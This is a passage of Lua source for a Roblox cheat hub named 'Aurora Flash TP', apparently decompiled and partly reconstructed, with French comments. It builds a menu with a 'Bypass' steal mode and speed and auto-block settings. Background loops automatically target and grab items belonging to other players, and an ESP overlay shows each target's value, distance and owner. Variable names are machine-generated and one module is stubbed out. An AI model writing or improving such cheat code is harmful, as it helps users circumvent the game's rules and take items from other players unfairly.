		tbl29 = ui.create("Frame", {Size = UDim2.fromOffset(160, 26), Position = UDim2.new(1, -160, 0.5, -13), BorderSizePixel = 0}, draw)
		ui.bindTheme(tbl29, "BackgroundColor3", "Field")
		ui.addCorner(tbl29, 8)
		local v191 = ui.create("Frame", {Size = UDim2.new(0.5, -4, 1, -4), Position = UDim2.fromOffset(2, 2), BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0}, tbl29)
		ui.modeHighlight = v191
		ui.addCorner(ui.modeHighlight, 6)
		ui.addStroke(ui.modeHighlight, 0)
		local tbl32, list34 = {"Normal", "Bypass"}, {}
		ui.modeButtons = list34
		for key42, item43 in tbl32 do
			local list35 = {}
			list35[91] = item43
			local v192 = ui.create("TextButton", {
				Size = UDim2.fromScale(0.5, 1),
				Position = UDim2.fromScale((key42 - 1) * 0.5, 0),
				BackgroundTransparency = 1,
				Text = "",
				ZIndex = 2,
			}, tbl29)
			ui.modeButtons[key42] = ui.create("TextLabel", {
				Size = UDim2.fromScale(1, 1),
				BackgroundTransparency = 1,
				FontFace = ui.fonts.Semi,
				TextSize = 11,
				Text = list35[91],
				ZIndex = 3,
			}, v192)
			ui.connect(v192.MouseButton1Click, function()
				ui.setConfig("StealMode", list35[91])
			end)
		end
		tbl32 = function()
			local bypass = ui.config.StealMode == "Bypass"
			ui.tween(ui.modeHighlight, {Position = if bypass then UDim2.new(0.5, 2, 0, 2) else UDim2.fromOffset(2, 2)}, 0.2)
			for index, label in ui.modeButtons do
				label.TextColor3 = if (index == 2) == bypass then ui.themer.Ink() else ui.theme.Sub
			end
		end
		tbl32()
		ui.onConfig("StealMode", tbl32)
		table.insert(ui.themer.Hooks, tbl32)
	end
	v18(v167, "Walk speed", "WalkSpeed", 20, 200, 5, "")
	floating(v167, "Ragdoll tech", "RagdollTech")
	floating(v167, "Pre Block", "PreBlock")
	v18(v167, "Block time", "PreBlockAt", 0, 1.3, 0.01, "s")
	v18(v167, "Block at", "PreBlockPct", 0, 100, 1, "%")
	draw = v122("Themes", "palette", 3)
	v167 = ui.create("ScrollingFrame", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ScrollBarThickness = 3,
		CanvasSize = UDim2.new(),
		AutomaticCanvasSize = Enum.AutomaticSize.Y,
	}, draw)
	ui.bindTheme(v167, "ScrollBarImageColor3", "Accent")
	ui.create("UIGridLayout", {CellSize = UDim2.new(0.5, -6, 0, 66), CellPadding = UDim2.fromOffset(8, 8), SortOrder = Enum.SortOrder.LayoutOrder}, v167)
	ui.create("UIPadding", {PaddingRight = UDim.new(0, 8), PaddingTop = UDim.new(0, 2), PaddingLeft = UDim.new(0, 2)}, v167)
	local list36 = {}
	local function v193()
		for key43, item44 in list36 do
			local line = ui.config
			local v194, line2, accent = line.Theme == key43, item44.Line
			if v194 then
				line = ui.theme
				accent = line.Accent
			else
				key43 = ui.theme
				accent = key43.Line
			end
			line2.Color = accent
			line, line2 = item44.Line, if v194 then 2 else 1
			line.Thickness = line2
			item44.Check.Visible = v194
			v194 = nil
			v194, item44.Item.BackgroundColor3 = ui.theme, ui.theme.Card
			line2 = nil
			line2, item44.Name.TextColor3 = ui.theme, ui.theme.Text
		end
	end
	for key44, item45 in tbl9 do
		local list37 = {}
		list37[94] = item45
		draw, tbl29 = list15[list37[94]], ui.create("TextButton", {
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			LayoutOrder = key44,
			BackgroundColor3 = ui.theme.Card,
		}, v167)
		ui.addCorner(tbl29, 12)
		local v195, list38 = ui.create("UIStroke", {Thickness = 1, Color = ui.theme.Line, ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, tbl29), ui.create("Frame", {Size = UDim2.new(1, -16, 0, 22), Position = UDim2.fromOffset(8, 8), BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0}, tbl29)
		ui.addCorner(list38, 7)
		key44 = ui.create("UIGradient", {Color = ColorSequence.new({ColorSequenceKeypoint.new(0, draw.Back), ColorSequenceKeypoint.new(0.3, draw.Accent), ColorSequenceKeypoint.new(0.7, draw.Accent2), ColorSequenceKeypoint.new(1, draw.Good)})}, list38)
		if list37[94] == "Rainbow" then
			list38 = {}
			for i7 = 0, 6, 1 do
				list38[#list38 + 1] = ColorSequenceKeypoint.new(i7 / 6, Color3.fromHSV(i7 / 6, 0.75, 1))
			end
			key44.Color = ColorSequence.new(list38)
		end
		list38, key44 = ui.create("TextLabel", {
			BackgroundTransparency = 1,
			Size = UDim2.new(1, -40, 0, 18),
			Position = UDim2.fromOffset(10, 38),
			FontFace = ui.fonts.Bold,
			TextSize = 13,
			TextColor3 = ui.theme.Text,
			Text = list37[94],
			TextXAlignment = Enum.TextXAlignment.Left,
		}, tbl29), ui.icons.Draw(tbl29, "check", 16, Color3.new(1, 1, 1))
		key44.Root.Position = UDim2.new(1, -26, 0, 40)
		ui.icons.Paint(key44, draw.Accent)
		list36[list37[94]] = {Item = tbl29, Line = v195, Check = key44.Root, Name = list38}
		ui.connect(tbl29.MouseButton1Click, function()
			ui.setConfig("Theme", list37[94])
		end)
	end
	table.insert(ui.themer.Hooks, v193)
	list5.Theme = function(name)
		ui.themer.Apply(name)
	end
	v167 = wait((v122("Settings", "sliders-horizontal", 4)))
	v122 = v134(v167, "Ranking", "dollar-sign")
	floating(v122, "Sort by value", "SortByValue")
	floating(v122, "Hide trash", "SkipTrash")
	v18(v122, "Trash below", "TrashIncome", 0, 500, 5, "M/s")
	v18(v122, "Keep above", "TrashPrice", 0, 100, 1, "$")
	tbl29 = v134(v167, "Interface", "keyboard")
	playerGui(tbl29, "Menu key", "MenuKey")
	v18(tbl29, "Transparency", "Transparency", 0, 90, 5, "%")
	v18(tbl29, "Scale", "Scale", 50, 150, 5, "%")
	v146(tbl29, "Reset", "refresh-cw", function()
		for key45, item46 in clone do
			local v196 = ui.setConfig
			v196(key45, item46, true)
		end
		local v197 = ui.saveConfig
		v197()
	end)
	v146(tbl29, "Unload", "power", function()
		S.StopHub()
	end, "Bad")
	ui.connect(ui.UserInputService.InputBegan, function(input6, arg57)
		if input6.UserInputType ~= Enum.UserInputType.Keyboard then
			return
		end
		local name2, v198 = input6.KeyCode.Name, ui.state
		if v198.Binding then
			local v199 = ui.state
			local binding, v200 = v199.Binding, ui.state
			v200.Binding = nil
			if input6.KeyCode == Enum.KeyCode.Escape then
				v200, v199 = ui.setConfig, ui.config
				v200(binding, v199[binding], true)
			elseif input6.KeyCode == Enum.KeyCode.Backspace then
				if binding == "FlashKey" then
					local v201 = ui.setConfig
					v201(binding, "")
				else
					local v202 = ui.setConfig
					v202(binding, name2)
				end
			else
				local v203 = ui.setConfig
				v203(binding, name2)
			end
			v200 = ui.nav
			for key46, item47 in v200.KeyPainters or {} do
				item47()
			end
			return
		end
		input6 = ui.UserInputService
		if input6:GetFocusedTextBox() then
			return
		end
		input6 = ui.config
		if name2 == input6.MenuKey then
			local v204, v205 = ui.toggleMenu, ui.state
			v204(not v205.Open)
			return
		end
		if arg57 then
			return
		end
		v198 = ui.config
		if v198.FlashKey ~= "" then
			arg57 = ui.config
			if name2 == arg57.FlashKey then
				task.spawn(ui.rescan)
			end
		end
	end)
	ui.connect(RunService.RenderStepped, function()
		local v206 = ui.windowGroup
		if not (v206.Visible) then
			return
		end
		v206 = ui.state
		if v206.Busy then
			local v207 = 0.5 + (0.5 * math.sin(os.clock() * 6))
			v177.Offset = Vector2.new((v207 * 0.3) - 0.15, 0)
		else
			v177.Offset = Vector2.zero
		end
		v88.Rotation = (os.clock() * 40) % 360
	end)
	v16(1, ui.renderRows)
	v16(0.25, function()
		v178()
	end)
	v16(0.05, function()
		local v208 = ui.config
		if v208.Theme ~= "Rainbow" then
			return
		end
		local v209, v210 = (os.clock() * 0.08) % 1, ui.theme
		v210.Accent = Color3.fromHSV(v209, 0.72, 1)
		v210 = ui.theme
		v210.Accent2 = Color3.fromHSV((v209 + 0.18) % 1, 0.78, 1)
		v208 = ui.themer
		v208.Paint(true, true)
		v209 = ui.nav
		v208, v210 = ui.nav, v209.Tabs[ui.nav.Tab]
		if v210 then
			v209 = ui.icons
			v209.Paint(v210.Glyph, ui.theme.Accent)
		end
	end)
	v16(0.5, function()
		S.RepairRig(LocalPlayer.Character)
	end)
	v16(0.2, function()
		local stealing = ui.state
		if stealing.Busy then
			return
		elseif S.Running then
			local v211 = ui.state
			if v211.Picked then
				return
			end
		else
			return
		end
		stealing = LocalPlayer:GetAttribute("Stealing")
		if stealing ~= nil then
			if stealing ~= false then
				return
			end
		end
		stealing = S.AutoGrab.Target()
		if stealing then
			if not (stealing.Slot) then
				return
			end
		else
			return
		end
		local v212 = ui.carried
		local v213 = v212.Carried[stealing.Model]
		if v213 then
			if not (v213[stealing.Slot]) then
				return
			end
		else
			return
		end
		v213 = v34()[1]
		if if v213 then v213.Model ~= stealing.Model else not v213 then
			S.AutoGrab.State.Status = "Waiting for " .. (stealing.Name .. " to come back")
			return
		end
		task.spawn(ui.removeESP, v213)
	end)
	do
		local ok3, result3 = pcall(function()
			-- module par joueur de l'origine : contenu inconnu, non recree
			return nil
		end)
		ui.slot95 = result3
		if ok3 and ui.slot95 then
			v122 = function()
			end
			for key47, item48 in Players:GetPlayers() do
				v122(item48)
			end
			ui.connect(Players.PlayerAdded, v122)
		end
	end
	v16(0.25, function()
		local stealing2 = ui.state
		if stealing2.Busy then
			return
		end
		stealing2 = LocalPlayer:GetAttribute("Stealing")
		if stealing2 ~= nil then
			if stealing2 ~= false then
				return
			end
		end
		local v214, part2 = v17()
		if not (part2) then
			return
		end
		stealing2 = v36()
		if stealing2 then
		else
			local v215 = 12
			for key48, item49 in v34() do
				key48 = (item49.Podium - part2.Position).Magnitude
				if key48 <= v215 then
					v215, stealing2 = key48, item49
				else
				end
			end
		end
		local target4
		if stealing2 then
			target4 = stealing2
		else
			local v216 = ui.state
			target4 = v216.Visible[1]
		end
		stealing2 = target4 or v34()[1]
		if not stealing2 then
			return
		end
		target4 = S.AutoGrab.Target()
		if target4 then
			if target4.PodiumModel == stealing2.PodiumModel then
				return
			end
		end
		if target4 then
			if S.AutoGrab.State.Active then
				if (target4.Podium - part2.Position).Magnitude <= 12 then
					return
				end
			end
		end
		S.AutoGrab.State.Enabled = true
		S.AutoGrab.Start(stealing2)
	end)
	local list39 = {}
	list39.Folder = ui.create("Folder", {Name = "FlashBlockESP"}, Workspace.CurrentCamera)
	list39.Anchor = ui.create("Part", {
		Name = "Anchor",
		Anchored = true,
		CanCollide = false,
		CanQuery = false,
		CanTouch = false,
		Size = Vector3.new(0.2, 0.2, 0.2),
		Transparency = 1,
	}, list39.Folder)
	list39.Tag = ui.create("BillboardGui", {
		Name = "TargetTag",
		AlwaysOnTop = true,
		LightInfluence = 0,
		MaxDistance = 1 / 0,
		Size = UDim2.fromOffset(260, 58),
		StudsOffsetWorldSpace = Vector3.new(0, 8, 0),
		Adornee = list39.Anchor,
		Enabled = false,
	}, list39.Folder)
	list39.Title = ui.create("TextLabel", {
		Size = UDim2.new(1, 0, 0, 30),
		BackgroundTransparency = 1,
		FontFace = ui.fonts.Bold,
		TextSize = 24,
		TextColor3 = Color3.new(1, 1, 1),
		TextStrokeTransparency = 0.2,
		Text = "",
	}, list39.Tag)
	list39.Info = ui.create("TextLabel", {
		Size = UDim2.new(1, 0, 0, 22),
		Position = UDim2.fromOffset(0, 32),
		BackgroundTransparency = 1,
		FontFace = ui.fonts.Bold,
		TextSize = 16,
		TextStrokeTransparency = 0.3,
		Text = "",
	}, list39.Tag)
	v16(0.05, function()
		local v217 = ui.config
		local target5 = if v217.TargetESP then v36() or S.AutoGrab.Target() else nil
		if target5 then
			if not (target5.Model.Parent) then
				list39.Tag.Enabled = false
				return
			end
		else
			list39.Tag.Enabled = false
			return
		end
		if list39.Folder.Parent ~= Workspace.CurrentCamera then
			list39.Folder.Parent = Workspace.CurrentCamera
		end
		list39.Anchor.CFrame = CFrame.new(target5.Podium)
		local v218, part3 = v17()
		local floored, title, name3 = if part3 then math.floor((part3.Position - target5.Podium).Magnitude + 0.5) else 0, list39.Title, if target5.Mutation then target5.Mutation .. (" " .. target5.Name) else target5.Name
		title.Text = name3
		list39.Info.Text = string.format("$%s  |  %dm  |  %s", v11(target5.Income or 0), floored, target5.Owner)
		floored = nil
		floored, list39.Info.TextColor3 = ui.theme, ui.theme.Accent
		list39.Tag.Enabled = true
	end)
	S.StopUI = function()
		local v219 = ui.configList
		for key49, item50 in v219 do
			item50.Alive = false
		end
		list39.Folder:Destroy()
		S.Skin.Theme = nil
		S.Skin.Version = S.Skin.Version + 1
	end
	ui.themer.Apply(ui.config.Theme, true)
	list5.Transparency(ui.config.Transparency)
	floating = ui.config.Floating
	for key50, item51 in floating do
		v167 = ui.cards.Cards[key50]
		if v167 then
			if type(item51) == "table" then
				ui.cards.Float(v167, tonumber(item51[1]) or 100, tonumber(item51[2]) or 100, tonumber(item51[3]))
			end
		end
	end
	ui.openTab("Targets")
	ui.renderRows()
	S.CleanupRun()
end

-- ============================================================================
-- Demarrage
-- ============================================================================
local function loadModule(folder, name)
	local parent = ReplicatedStorage:WaitForChild(folder, 15)
	local module = parent and parent:WaitForChild(name, 15)
	local ok, result = pcall(function() return require(module) end)
	if ok and type(result) == "table" then
		return result
	end
	warn("[Aurora Flash TP] Module introuvable : " .. folder .. "." .. name)
	return nil
end

S.Data.Animals = loadModule("Datas", "Animals")
S.Data.Mutations = loadModule("Datas", "Mutations")
S.Data.Traits = loadModule("Datas", "Traits")
S.Data.Game = loadModule("Datas", "Game")
S.Data.PlotController = loadModule("Controllers", "PlotController")
-- valeur d'origine inconnue : on garde celle du joueur
S.BackroomsSpeed = LocalPlayer and LocalPlayer:GetAttribute("BackroomsEventSpeed")

S.StartHub_UI()